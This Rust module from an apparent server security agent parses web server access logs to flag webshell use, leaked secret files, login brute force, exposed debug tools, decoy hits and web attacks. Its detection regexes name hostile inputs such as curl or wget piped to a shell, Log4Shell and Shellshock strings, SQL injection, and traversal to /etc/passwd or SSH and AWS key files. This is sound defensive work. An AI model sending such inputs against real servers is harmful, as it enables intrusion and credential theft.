//! Access logs of nginx and Apache (plan C2, round 3).
//!
//! The agent analyzes the logs itself and reports only findings – no full logs (data volume,
//! visitor IPs). Detected are:
//! - **Request to a newly created PHP file** (from file monitoring of the last 7 days) → a webshell is being used
//! - **POST to PHP in upload directories**
//! - **Sensitive file served** (200 on `.env`, `.git/`, database dumps, backups, phpinfo …)
//! - **WordPress logins**: failed attempts aggregated per IP, success individually → "brute force → login" chain on server
//! - **Risky backend actions** (package C): new admin users, uploaded/edited code, enabled extensions in WordPress,
//!   Shopware 6, Magento 2 and Nextcloud – from the request line only (no request bodies, no database access)
//!
//! Formats: combined / common, optionally with a leading `vhost:port` (vhost_combined).
use std::collections::HashMap;
use std::io::{Read, Seek, SeekFrom};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use regex::Regex;
use tyrosd_proto::{Detection, LoginEvent};

pub mod outside;
pub mod servers;
pub mod share;

fn now_s() -> i64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)
}

/// Decoys (plan "decoy credentials"): secret address and file name per decoy, set by the agent at startup and after
/// every creation/removal. The secret address is only in the decoy file – whoever requests it has read the file.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct DecoyWeb {
    pub id: u64,
    /// e.g. "/admin-backup-7f3a/" (always with a random part), empty = no secret address
    pub url_path: String,
    /// file name of the decoy file (retrieval via the web = scanner, not an intrusion)
    pub file_name: String,
}

static DECOYS: std::sync::RwLock<Vec<DecoyWeb>> = std::sync::RwLock::new(Vec::new());

pub fn set_decoys(v: Vec<DecoyWeb>) {
    *DECOYS.write().unwrap_or_else(|e| e.into_inner()) = v;
}

/// Hit of a request on a decoy: (decoy, true = secret address, false = decoy file retrieved)
pub fn decoy_hit(path: &str) -> Option<(DecoyWeb, bool)> {
    let list = DECOYS.read().unwrap_or_else(|e| e.into_inner());
    for d in list.iter() {
        let u = d.url_path.trim_end_matches('/');
        if u.len() >= 8 && (path == u || path.starts_with(&format!("{u}/")) || path.starts_with(&format!("{u}?"))) {
            return Some((d.clone(), true));
        }
    }
    for d in list.iter() {
        if !d.file_name.is_empty() && path.rsplit('/').next() == Some(d.file_name.as_str()) {
            return Some((d.clone(), false));
        }
    }
    None
}

/// A request from the access log.
#[derive(Debug, Clone, PartialEq)]
pub struct Req {
    pub vhost: String,
    pub ip: String,
    pub method: String,
    pub path: String,
    pub query: String,
    pub status: u16,
    pub size: u64,
    pub ua: String,
}

fn re_line() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r#"^(?:(\S+):\d+ )?(\S+) \S+ \S+ \[[^\]]+\] "([A-Z]{3,10}) (\S+)(?: [^"]*)?" (\d{3}) (\d+|-)(?: "[^"]*" "([^"]*)")?"#).unwrap()
    })
}

/// URL decoding (%xx), invalid sequences are left as they are.
fn url_decode(s: &str) -> String {
    decode(s, false)
}

/// URL decoding of a query value in form encoding: additionally `+` → space (0.9.13; browsers, curl
/// `--data-urlencode` and many scanners write spaces as `+`)
fn form_decode(s: &str) -> String {
    decode(s, true)
}

fn decode(s: &str, plus: bool) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if plus && b[i] == b'+' {
            out.push(b' ');
            i += 1;
            continue;
        }
        if b[i] == b'%' && i + 2 < b.len() {
            // %00 is left as is (a null character breaks database/JSON and is an attack pattern anyway)
            if let Some(v) = s.get(i + 1..i + 3).and_then(|h| u8::from_str_radix(h, 16).ok()).filter(|v| *v != 0) {
                out.push(v);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

pub fn parse_line(line: &str) -> Option<Req> {
    let c = re_line().captures(line)?;
    let target = &c[4];
    let (path, query) = target.split_once('?').unwrap_or((target, ""));
    Some(Req {
        vhost: c.get(1).map(|m| m.as_str().to_string()).unwrap_or_default(),
        ip: c[2].to_string(),
        method: c[3].to_string(),
        path: url_decode(path),
        query: query.chars().take(200).collect(),
        status: c[5].parse().ok()?,
        size: c[6].parse().unwrap_or(0),
        ua: c.get(7).map(|m| m.as_str().chars().take(160).collect()).unwrap_or_default(),
    })
}

/// Archive or database dump – a typical way to carry data off through the website (L6, 0.9.4)
pub fn is_archive(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    [".zip", ".tar", ".tar.gz", ".tgz", ".tar.bz2", ".tar.xz", ".gz", ".7z", ".rar", ".sql", ".sql.gz", ".dump", ".bak"].iter().any(|e| l.ends_with(e))
}

/// Smallest file size for the "response far smaller than the file" check of `web_sensitive_file_served`
const TRUNCATED_MIN_FILE: u64 = 4096;

/// A response counts as a catch-all placeholder only below this many bytes (and below 1 % of the file). Bigger partial
/// answers (aborted downloads of a dump, a few ten kB are enough to leak credentials) stay a real hit.
const PLACEHOLDER_MAX_BYTES: u64 = 1024;

/// at least this many bytes served count as a real download of an archive
pub const ARCHIVE_MIN_BYTES: u64 = 1024 * 1024;

fn is_php(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    [".php", ".phtml", ".phar", ".php5", ".php7", ".pht"].iter().any(|e| l.ends_with(e))
}

/// Files that should never be served publicly (status 200 with content = data leak).
pub fn sensitive(path: &str) -> Option<&'static str> {
    let l = path.to_ascii_lowercase();
    let name = l.rsplit('/').next().unwrap_or("");
    if name == ".env" || name.starts_with(".env.") {
        return Some("Environment file with credentials (.env)");
    }
    // copy of the environment file under another name (`env.txt`, `env-sicherung.txt`, `env_backup`, `env.production`):
    // Laravel, Symfony and Shopware keep their secrets in `.env`; a copy in the webroot is as bad as the file itself. Not
    // `env.js`/`env.php` (public front-end settings, Magento configuration) and not names such as `environment.txt`.
    if let Some(rest) = name.trim_start_matches('.').strip_prefix("env").filter(|r| !r.is_empty() && r.starts_with(['.', '-', '_'])) {
        let ext = rest.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
        let word = ["backup", "sicherung", "kopie", "copy", "old", "bak"].iter().any(|w| rest.contains(w));
        let kind = ["txt", "bak", "old", "orig", "save", "backup", "swp", "1", "local", "production", "prod", "staging", "dev", "copy"].contains(&ext);
        if (kind || word) && !["js", "mjs", "json", "php", "css", "html"].contains(&ext) {
            return Some("Environment file with credentials (.env)");
        }
    }
    if l.contains("/.git/") || l.ends_with("/.git") {
        return Some("Git directory (source code, credentials)");
    }
    if l.contains("/.svn/") || name == ".htpasswd" || name == ".htaccess.bak" {
        return Some("Version control or password file");
    }
    if [".sql", ".sql.gz", ".sql.zip", ".sql.bz2", ".dump"].iter().any(|e| name.ends_with(e)) {
        return Some("Database dump");
    }
    if ["wp-config", "config", "configuration", "env.php", "settings.php", "localsettings.php", "parameters", "localconfiguration", "additionalconfiguration", "settings.local", "services.yml"].iter().any(|b| name.starts_with(b))
        && [".bak", ".old", ".orig", ".save", ".swp", "~", ".txt", ".backup", ".1"].iter().any(|e| name.ends_with(e))
    {
        return Some("Backup copy of a configuration file");
    }
    if ["backup.zip", "backup.tar.gz", "backup.tgz", "site.zip", "www.zip", "htdocs.zip", "public_html.zip", "backup.sql"].contains(&name) {
        return Some("Full backup");
    }
    if ["phpinfo.php", "info.php", "php_info.php"].contains(&name) {
        return Some("phpinfo() (server details)");
    }
    if l == "/server-status" || l == "/server-info" {
        return Some("Apache status page");
    }
    None
}

/// Only dump and archive addresses (`.sql`, `.sql.gz`, `.dump`, `backup.zip`, …) can be a catch-all placeholder: a few
/// bytes of such a file are worthless. Small, highly sensitive files (`.env`, `.git/config`, `wp-config.php.bak`, `.htpasswd`)
/// leak even with a few served bytes, so they are always a hit (review 2 F9).
fn placeholder_candidate(path: &str) -> bool {
    matches!(sensitive(path), Some("Database dump" | "Full backup"))
}

fn in_upload_dir(p: &str) -> bool {
    let l = p.to_ascii_lowercase();
    ["/uploads/", "/upload/", "/images/", "/media/", "/files/", "/tmp/", "/cache/", "/assets/"].iter().any(|d| l.contains(d))
}

/// Newly created PHP files from file monitoring (path → (time, creating process)), 7 days.
#[derive(Default)]
pub struct RecentPhp {
    files: Mutex<HashMap<String, (i64, String)>>,
}

impl RecentPhp {
    pub const KEEP_S: i64 = 7 * 86400;

    /// Record a file event (created/renamed PHP files and archives/dumps in web directories)
    pub fn note(&self, path: &str, comm: &str) {
        if !(is_php(path) || is_archive(path)) || !(path.starts_with("/var/www/") || path.starts_with("/srv/") || path.starts_with("/home/")) {
            return;
        }
        let mut f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        if f.len() >= 20_000 {
            let cut = now_s() - Self::KEEP_S;
            f.retain(|_, (t, _)| *t > cut);
            if f.len() >= 20_000 {
                return; // e.g. large deploys without a marker – limit memory
            }
        }
        f.insert(path.to_string(), (now_s(), comm.to_string()));
    }

    /// Does the URL path (end of the file path) match a newly created file?
    pub fn find(&self, url_path: &str) -> Option<(String, i64, String)> {
        if !(is_php(url_path) || is_archive(url_path)) || url_path.len() < 5 {
            return None;
        }
        let cut = now_s() - Self::KEEP_S;
        let f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        f.iter()
            .filter(|(p, (t, _))| *t > cut && p.ends_with(url_path))
            .max_by_key(|(_, (t, _))| *t)
            .map(|(p, (t, c))| (p.clone(), *t, c.clone()))
    }

    pub fn save(&self, path: &str) {
        let cut = now_s() - Self::KEEP_S;
        let f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        let v: Vec<_> = f.iter().filter(|(_, (t, _))| *t > cut).map(|(p, (t, c))| serde_json::json!([p, t, c])).collect();
        let _ = std::fs::write(path, serde_json::Value::Array(v).to_string());
    }

    pub fn load(&self, path: &str) {
        let Ok(s) = std::fs::read_to_string(path) else { return };
        let Ok(serde_json::Value::Array(v)) = serde_json::from_str(&s) else { return };
        let mut f = self.files.lock().unwrap_or_else(|e| e.into_inner());
        for e in v {
            if let (Some(p), Some(t), Some(c)) = (e[0].as_str(), e[1].as_i64(), e[2].as_str()) {
                f.insert(p.to_string(), (t, c.to_string()));
            }
        }
    }
}

/// Result of evaluating a line.
#[derive(Debug)]
pub enum Out {
    Detect(Detection),
    Login(LoginEvent),
}

/// Evaluation across all logs (failed attempts per IP, deduplication, limiting).
pub struct Analyzer {
    recent: Arc<RecentPhp>,
    /// Webroots from the web server configuration; empty = unknown (then no check is done)
    pub roots: Vec<String>,
    /// Webroot → domain(s) from `server_name`/`ServerName` or the Plesk directory name
    pub sites: HashMap<String, String>,
    logins: tyrosd_source_auth::Aggregator,
    seen: HashMap<String, Instant>,
    budget: (Instant, u32),
    /// Probing by scanners (IP → counts per path), reported every 10 min as statistics
    probes: HashMap<String, Probe>,
    probes_since: Instant,
    /// an IP reached `PROBES_URGENT` or made an attack attempt → send the statistics soon (at most every `PROBES_EARLY`)
    probes_urgent: bool,
    /// an unambiguous attack attempt (B8) → send at once (at most every `PROBES_SURE`)
    probes_sure: bool,
    /// Apache modules for /server-status and /server-info loaded? (status, info)
    pub handlers: (bool, bool),
    /// per website: sizes of the fallback page served with 200 for non-existent addresses
    fallback: HashMap<String, Vec<u64>>,
    /// Sizes of 302 responses to requests other than the login, per website/log ("redirects everything", e.g. plugins
    /// that hide wp-login.php – real case: a website answers everything with 302 → /)
    redirects: HashMap<String, Vec<u64>>,
    /// failed logins per IP (count, since) – a backend action right after a brute-force wave is rated higher
    fails: HashMap<String, (u32, Instant)>,
    /// WordPress login that looks successful (302 without page) – confirmed only when the same IP then loads
    /// /wp-admin with 200 within `WP_CONFIRM`; otherwise it counts as an attempt (data check 29.11.2026: redirect
    /// plugins answer POST /wp-login.php with a short 302 on sites without WordPress)
    pending_wp: HashMap<String, (Instant, LoginEvent)>,
    /// Login brute force (0.9.17): per IP the weighted attempts on login addresses in the current window, and whether the
    /// IP was already reported in it. At most `BF_MAX_IPS` entries – a flood from outside never grows memory.
    bf: HashMap<String, (Instant, u32, bool)>,
}

/// Probing requests of one IP after which the statistics go out early (default threshold of the measure "web scanner")
const PROBES_URGENT: u32 = 50;
/// Early statistics at most this often (comparison run 05.12.2026: scanner block came only up to 10 min after the scan)
const PROBES_EARLY: Duration = Duration::from_secs(15);
/// After an unambiguous attack attempt (B8, 0.9.15) the statistics go out at once – at most this often
const PROBES_SURE: Duration = Duration::from_secs(2);

/// Probing of one IP within the statistics window
#[derive(Default)]
struct Probe {
    n: u32,
    /// unambiguous attack attempts (B8)
    sure: u32,
    /// all requests with an attack pattern in this window (m1_att; `paths` keeps only 20 and the statistics send 8 of them)
    att: u32,
    paths: HashMap<String, PathStat>,
}

/// One probed path: count, responses (B7, 0.9.15: status codes and the size range the web server answered with – an
/// injection answered with 200 and an unusual size differs from one answered with 403), unambiguous attack (B8)
#[derive(Default)]
struct PathStat {
    n: u32,
    /// (status, count), at most 6 different
    status: Vec<(u16, u32)>,
    /// smallest and largest response in bytes
    bytes: Option<(u64, u64)>,
    sure: bool,
    /// answered request to a web installer (`/core/install.php`): the central server decides whether that is a break-in
    inst: bool,
    /// login brute force of this IP on this address (0.9.17, `note_login_attempt`): kept among the paths sent
    bf: bool,
}

impl PathStat {
    fn note(&mut self, r: &Req, sure: bool) {
        self.n += 1;
        self.sure |= sure;
        if let Some(e) = self.status.iter_mut().find(|(s, _)| *s == r.status) {
            e.1 += 1;
        } else if self.status.len() < 6 {
            self.status.push((r.status, 1));
        }
        self.bytes = Some(match self.bytes {
            Some((lo, hi)) => (lo.min(r.size), hi.max(r.size)),
            None => (r.size, r.size),
        });
    }

    fn json(&self) -> serde_json::Value {
        let st: serde_json::Map<String, serde_json::Value> = self.status.iter().map(|(s, n)| (s.to_string(), (*n).into())).collect();
        let mut v = serde_json::json!({ "st": st });
        if let Some((lo, hi)) = self.bytes {
            v["b"] = serde_json::json!([lo, hi]);
        }
        if self.sure {
            v["sure"] = true.into();
        }
        if self.inst {
            v["inst"] = true.into();
        }
        v
    }
}

/// Time window in which a WordPress login must be followed by a /wp-admin page
const WP_CONFIRM: Duration = Duration::from_secs(120);

/// Does Apache load mod_status / mod_info? Without an Apache configuration (e.g. nginx only) neither page exists.
pub fn apache_handlers() -> (bool, bool) {
    let mut h = (false, false);
    for d in ["/etc/apache2/mods-enabled", "/etc/httpd/conf.modules.d", "/etc/httpd/conf", "/etc/httpd/conf.d"] {
        let Ok(rd) = std::fs::read_dir(d) else { continue };
        for e in rd.flatten() {
            let s = std::fs::read_to_string(e.path()).unwrap_or_default();
            for l in s.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
                h.0 |= l.contains("LoadModule status_module");
                h.1 |= l.contains("LoadModule info_module");
            }
        }
    }
    h
}

/// Web installer of a CMS (Drupal `/core/install.php`, Drupal 7 `/install.php`, `…/install.php` in general). Installers of
/// other well-known software are left out (WordPress `/wp-admin/install.php`, Joomla `/installation/`, phpMyAdmin).
pub fn installer_path(path: &str) -> bool {
    let l = path.split('?').next().unwrap_or("").to_ascii_lowercase();
    (l.ends_with("/core/install.php") || l.ends_with("/install.php"))
        && !["/wp-admin/", "/administrator/", "/installation/", "/phpmyadmin/"].iter().any(|x| l.contains(x))
}

/// Login brute force (0.9.17): attempts of one IP on login addresses within `BF_WINDOW` from which the IP is reported
const BF_MIN: u32 = 15;
const BF_WINDOW: Duration = Duration::from_secs(120);
/// IPs tracked at the same time (a flood from outside never grows the memory beyond this)
const BF_MAX_IPS: usize = 2000;
/// A `system.multicall` with many passwords is one request: its answer (one fault entry per password) is far bigger than
/// the answer to a normal call – such an answer counts as a whole series
const BF_XMLRPC_BIG: u64 = 8000;

/// Login address of a well-known application (path table, only method, path, status and size from the access log – no
/// request bodies, no passwords). `Some(weight)` for a request that looks like a login attempt: a POST to the login form or
/// token address of WordPress (`wp-login.php`, `xmlrpc.php`), Shopware (`/api/oauth/token`, `/account/login`), Nextcloud and
/// Laravel (`/login`), Drupal (`/user/login`), TYPO3 (`/typo3/login`), Joomla (`/administrator`), Magento (`/admin`, REST
/// token); for Nextcloud also a refused (401, throttled 429) request to `/remote.php/` or `/ocs/`. Addresses that do not exist (404) and
/// requests for the form (GET) do not count.
pub fn login_attempt(r: &Req) -> Option<u32> {
    if matches!(r.status, 404 | 410) {
        return None;
    }
    let l = r.path.to_ascii_lowercase();
    let l = l.trim_end_matches('/');
    if matches!(r.status, 401 | 429) && (l.contains("/remote.php/") || l.contains("/ocs/")) {
        return Some(1);
    }
    if r.method != "POST" {
        return None;
    }
    if l.ends_with("/xmlrpc.php") {
        return Some(if r.status == 200 && r.size >= BF_XMLRPC_BIG { BF_MIN } else { 1 });
    }
    // forms that other pages of the same program also post to: only without a query (`/administrator/index.php?option=…`
    // is the admin saving an article, `/wp-login.php?action=lostpassword` no login)
    if l.ends_with("/wp-login.php") || l.ends_with("/administrator/index.php") {
        return (r.query.is_empty() || r.query.contains("action=login")).then_some(1);
    }
    const PATHS: &[&str] = &[
        "/api/oauth/token", "/account/login", "/user/login", "/typo3/login", "/administrator", "/admin", "/admin/login", "/admin/index/index", "/login",
        "/index.php/login", "/index.php/admin", "/customer/account/loginpost", "/rest/v1/integration/admin/token",
        "/rest/v1/integration/customer/token", "/wp-json/jwt-auth/v1/token", "/api/login", "/api/auth/login",
    ];
    PATHS.iter().any(|p| l.ends_with(p)).then_some(1)
}

/// Debug and administration tools of frameworks that must never answer a stranger (lab 10.12.2026, `debug-seite`): Laravel
/// Ignition (remote code execution, CVE-2021-3129), debugbar, Symfony profiler and `app_dev.php`, Telescope and Horizon, the
/// TYPO3 Install Tool. A 2xx answer to a request means the page is reachable. Returns (what, severity). Only the path.
pub fn exposed_tool(path: &str) -> Option<(&'static str, &'static str)> {
    let l = path.to_ascii_lowercase();
    let seg = |s: &str| l.contains(&format!("/{s}/")) || l.ends_with(&format!("/{s}"));
    if seg("_ignition") {
        Some(("Laravel Ignition debug interface (code execution risk)", "high"))
    } else if seg("_debugbar") || seg("_profiler") || seg("_wdt") {
        Some(("Framework debug toolbar/profiler (configuration, queries, secrets)", "high"))
    } else if l.ends_with("/app_dev.php") || l.contains("/app_dev.php/") || l.ends_with("/config.php") && l.contains("/web/config.php") {
        Some(("Symfony development front controller (debug mode)", "high"))
    } else if seg("telescope") || seg("horizon") {
        Some(("Laravel Telescope/Horizon dashboard", "medium"))
    } else if l.ends_with("/typo3/install.php") || l.contains("/typo3/sysext/install/") && !l.contains("/resources/") {
        Some(("TYPO3 Install Tool", "high"))
    } else {
        None
    }
}

/// Typical scanner targets that do not count as "sensitive file served" (admin tools, exploits of well-known software)
pub fn scanner_path(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    ["phpmyadmin", "/pma/", "/adminer", "/vendor/phpunit", "/cgi-bin/", "/boaform", "/actuator", "/hnap1", "/.aws", "/.ssh", "/.docker",
        "/wp-admin/setup-config.php", "/wp-config", "/config.json", "/.vscode", "/.idea", "/telescope", "/_ignition", "/solr/", "/owa/",
        "/autodiscover", "/geoserver", "/console", "/manager/html", "/shell", "/eval-stdin", "/.well-known/security.txt.bak"]
        .iter()
        .any(|p| l.contains(p))
}

/// Unambiguous attack pattern in the request line (path + query, URL-decoded twice) or in the user agent – web attacks
/// such as SQL injection, XSS, path traversal, command/code injection and known attack tools (comparison run 05.12.2026:
/// 0 of 20 OWASP CRS tests recognised). Only what is in the access log (no request bodies, no other headers).
/// Result: short kind for the statistics; the central server blocks such an IP with the measure "web scanner".
///
/// 0.9.13: the patterns are checked on the path and on **every query parameter on its own** (the raw query split at
/// `&`, each `key=value` decoded twice; with `+` also in form encoding), no longer on path + whole query as one text –
/// the `&` between two parameters is no command chaining (live 07.12.2026: `…&ids%5B%5D=4824…`, Joomla `…&id=5` were
/// `[attack:command]`). An `&` inside a value (`%26`) still counts.
pub fn attack_pattern(r: &Req) -> Option<&'static str> {
    let path = url_decode(&r.path);
    let (plain, form) = query_parts(&r.query);
    let q = url_decode(&url_decode(&r.query));
    // the 0.9.12 text (path + whole query): all rules except `command` keep matching on it as well, so nothing that
    // 0.9.12 recognised is lost – a payload split by the first `?` (`GET /<?php echo 1;?>`) or spanning a raw `&`
    // (review 07.12.2026); only the `&`-as-operator part of `command` is judged per parameter
    let joined = if q.is_empty() { None } else { Some(format!("{path}?{q}")) };
    for (k, re) in base_rules() {
        // form encoding turns `+%26+` into " & " – a lone `&` between blanks in free text is no background job
        let form_re = if *k == "command" { command_form() } else { re };
        let whole = *k != "command" && joined.as_deref().is_some_and(|j| re.is_match(j));
        if whole || re.is_match(&path) || plain.iter().any(|p| re.is_match(p)) || form.iter().any(|p| form_re.is_match(p)) {
            return Some(k);
        }
        // CGI programs that read QUERY_STRING unsplit (routers, `?1.1.1.1&wget …`): a raw `&` before a command still
        // counts unless the word is a parameter name (`&id=5`, `&cat[]=3`)
        if *k == "command" && !q.is_empty() && amp_command().is_match(&q) {
            return Some(k);
        }
    }
    // narrow additions only in query values (0.9.13, CRS 930100-2, 930120-4, 942140-1); scanners requesting such paths
    // stay probing statistics with a threshold
    let db_tool = db_tool(&r.path) && (200..400).contains(&r.status);
    for (k, re) in query_rules() {
        // database tools (Adminer, phpMyAdmin, phpPgAdmin) name system catalogs in their own URLs once logged in
        if db_tool && *k == "sqli" {
            continue;
        }
        if plain.iter().chain(form.iter()).any(|p| re.is_match(p)) {
            return Some(k);
        }
    }
    // Nikto probes the 404 handling first with `PUT /nikto-test-<random>.html` – even with a forged user agent, seconds before its
    // first plugin request (lab 10.12.2026: under load the scan reached its CGI paths only after 40 s)
    if r.path.to_ascii_lowercase().contains("/nikto-test-") {
        return Some("tool");
    }
    ua_tool().is_match(&r.ua).then_some("tool")
}

/// B8 (0.9.15): an attack attempt that is unambiguous on its own – the central server may block the address at the
/// first one instead of after a count: SQL injection with `UNION SELECT`, `EXTRACTVALUE`/`UPDATEXML`, `SLEEP`/
/// `BENCHMARK`/`PG_SLEEP` with a number or `WAITFOR DELAY`; command injection that downloads and runs code, `${IFS}`,
/// Log4Shell (`${jndi:`), Shellshock; traversal to `/etc/passwd|shadow` or `/proc/self/environ`; PHP-CGI argument
/// injection (`allow_url_include=1`, `auto_prepend_file=php://…`), PHP code with a command function in the request.
/// Never XSS, attack tools by user agent or a plain `command` match (live 07.12.2026: an application's own
/// `…&ids[]=…` was once `[attack:command]` – a block at the first hit would have locked out its user).
/// `kind` is the result of `attack_pattern` (the request must be an attack at all); the unambiguous patterns are checked
/// across kinds (`php://input` in a PHP-CGI injection is first classified as traversal).
pub fn unambiguous_attack(r: &Req, kind: &str) -> bool {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    let rules = R.get_or_init(|| {
        compile(vec![
            ("sqli", r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\b(?:extractvalue|updatexml)\s*\(|\b(?:sleep|pg_sleep|benchmark)\s*\(\s*\d|\bwaitfor\s+delay\s+'".into()),
            ("command", r"\b(?:wget|curl|tftp|busybox\s+wget)\s+\S+.{0,120}?(?:\|\s*(?:ba|da|z)?sh\b|;\s*(?:ba|da|z)?sh\s|\bchmod\s+(?:\+x|[0-7]{3})|-O-?\s*\|)|\$\{IFS\}|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}".into()),
            ("traversal", r"/etc/(?:passwd|shadow)\b|/proc/self/environ\b".into()),
            ("code", r"allow_url_include\s*=\s*(?:1|on|true)\b|auto_prepend_file\s*=\s*(?:php|data|https?)://|<\?php\b.{0,60}\b(?:system|passthru|shell_exec|exec|popen|proc_open)\s*\(".into()),
        ])
    });
    if kind.is_empty() || kind == "xss" {
        return false;
    }
    let path = url_decode(&url_decode(&r.path));
    let (plain, form) = query_parts(&r.query);
    let q = url_decode(&url_decode(&r.query));
    rules.iter().any(|(k, re)| {
        re.is_match(&path) || re.is_match(&q) || plain.iter().chain(form.iter()).any(|p| re.is_match(p))
            // Log4Shell or Shellshock in the user agent (classified as `tool`)
            || (*k == "command" && re.is_match(&r.ua))
    })
}

/// Blank between SQL words: white space, `+` (form encoding in a path) or an inline comment `/**/`
const SQL_SEP: &str = r"(?:\s|\+|/\*[^*]{0,20}\*/)+";

/// Command verbs after a shell operator (shared by the command patterns)
const VERBS: &str = "id|uname|whoami|cat|ls|wget|curl|nc|ncat|bash|sh|python3?|perl|ping|nslookup|echo";

fn compile(list: Vec<(&'static str, String)>) -> Vec<(&'static str, Regex)> {
    list.into_iter().map(|(k, re)| (k, Regex::new(&format!("(?i){re}")).unwrap())).collect()
}

fn base_rules() -> &'static [(&'static str, Regex)] {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    R.get_or_init(|| {
        compile(vec![
            // 0.9.14: column counting `ORDER BY 3-- -` and boolean probing `1 AND 1=1--` only together with an SQL comment
            // right after the number (a bare `--` occurs in ordinary data and never counts); blanks also as `+` or `/**/`
            ("sqli", format!(r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\binformation_schema\b|\b(?:sleep|benchmark|pg_sleep|extractvalue|updatexml)\s*\(|'\s*(?:or|and)\s+'?\w+'?\s*=\s*'?\w|\bwaitfor\s+delay\b|;\s*(?:drop|shutdown)\s|\border{SQL_SEP}by{SQL_SEP}\d+(?:{SQL_SEP})?(?:--|#|/\*)|\b\d+{SQL_SEP}(?:and|or){SQL_SEP}\d+(?:{SQL_SEP})?=(?:{SQL_SEP})?\d+(?:{SQL_SEP})?(?:--|#|/\*)")),
            ("xss", r"<\s*/?\s*script|<[^>]*\bon[a-z]{3,}\s*=|javascript\s*:|document\s*\.\s*(?:cookie|domain|write)|\balert\s*\(|<\s*(?:iframe|object|embed)\b".into()),
            // "(^|[^.]).." : shortened links ".../" that crawlers request are not traversal (live logs 05.12.2026)
            ("traversal", r"(?:^|[^.])\.\.[/\\]|/etc/(?:passwd|shadow|group|hosts)\b|/proc/self/|\b(?:php|file|expect|phar|zip|data|glob)://|\\windows\\|boot\.ini".into()),
            // 0.9.13: `${IFS}` (blank replacement in shell injections) counts on its own
            ("command", format!(r"(?:[;|`&]|\$\()\s*(?:{VERBS})\b|/bin/(?:ba|z|da|k)?sh\b|\$\{{jndi:|\(\)\s*\{{\s*:\s*;\s*\}}|\$\{{IFS\}}")),
            ("code", r"\b(?:base64_decode|eval|assert|system|passthru|shell_exec|proc_open|popen|phpinfo|file_get_contents|fsockopen)\s*\(|<\?php|allow_url_include|auto_prepend_file".into()),
        ])
    })
}

/// `command` for form-decoded values: `&&`, `x&id`, `x &id` count, a lone `&` between blanks ("rock & cat") does not
fn command_form() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(&format!(
            r"(?i)(?:[;|`]|\$\(|&&|(?:^|[^\s&])&)\s*(?:{VERBS})\b|&(?:{VERBS})\b|/bin/(?:ba|z|da|k)?sh\b|\$\{{jndi:|\(\)\s*\{{\s*:\s*;\s*\}}|\$\{{IFS\}}"
        ))
        .unwrap()
    })
}

/// raw `&` + command verb in the whole decoded query, unless the verb is a parameter name (followed by `=`, `[`, or a
/// `.`/`-` name part up to `=`, `[` or `&`: `&id.x=12`); `&python3.8 -c`, `&nc.traditional -e` still count (review 07.12.2026)
fn amp_command() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(&format!(r"(?i)&\s*(?:{VERBS})(?:[^\w=\[.\-]|$|[.\-][\w.\-]*[^\w=\[.\-&])")).unwrap())
}

/// Checked only on query values (0.9.13)
fn query_rules() -> &'static [(&'static str, Regex)] {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    R.get_or_init(|| {
        compile(vec![
            // two or more "..." segments in a row, Windows system INI files (CRS 930100-2), secret files of a home folder
            // with path context – a bare key file name (search for "id_rsa") does not count (CRS 930120-4)
            ("traversal", r"(?:\.{3,}[/\\]+){2}|\b(?:win|system)\.ini\b|(?:^|[=/\\~])\.ssh[/\\](?:id_[a-z0-9]+|authorized_keys2?)\b|(?:^|[=/\\~])\.(?:bash|zsh|sh|ash|mysql|psql)_history\b|(?:^|[=/\\~])\.aws[/\\]credentials\b".into()),
            // system catalogs and user tables of PostgreSQL, MySQL, MSSQL, Access, SQLite (CRS 942140-1) – like
            // information_schema in `sqli`
            ("sqli", r"\b(?:pg_catalog|pg_shadow|pg_user|pg_authid|mysql\.user|sys\.(?:objects|sql_logins|server_principals)|sysobjects|msysobjects|msysaccessobjects|sqlite_master)\b".into()),
        ])
    })
}

fn ua_tool() -> &'static Regex {
    static UA: OnceLock<Regex> = OnceLock::new();
    UA.get_or_init(|| {
        Regex::new(r"(?i)\b(?:nikto|sqlmap|nmap scripting engine|masscan|dirbuster|gobuster|wpscan|nuclei|acunetix|nessus|openvas|w3af|havij|arachni|skipfish|zmeu|ffuf|feroxbuster|wfuzz|jaeles|commix|fimap|netsparker|whatweb)\b|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}").unwrap()
    })
}

/// Database tools in the webroot – their own URLs carry catalog names (`?ns=pg_catalog`)
fn db_tool(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    ["phpmyadmin", "/pma/", "adminer", "phppgadmin"].iter().any(|t| l.contains(t))
}

/// Query split at the raw `&` (no cap on the count: the query is cut at 200 characters anyway, and a cap of 64 let dummy
/// parameters hide the payload – review 07.12.2026): every `key=value`
/// decoded twice, and – if it contains `+` – once more in form encoding
fn query_parts(q: &str) -> (Vec<String>, Vec<String>) {
    let (mut plain, mut form) = (Vec::new(), Vec::new());
    for seg in q.split('&').filter(|s| !s.is_empty()) {
        plain.push(url_decode(&url_decode(seg)));
        if seg.contains('+') {
            form.push(url_decode(&form_decode(seg)));
        }
    }
    (plain, form)
}

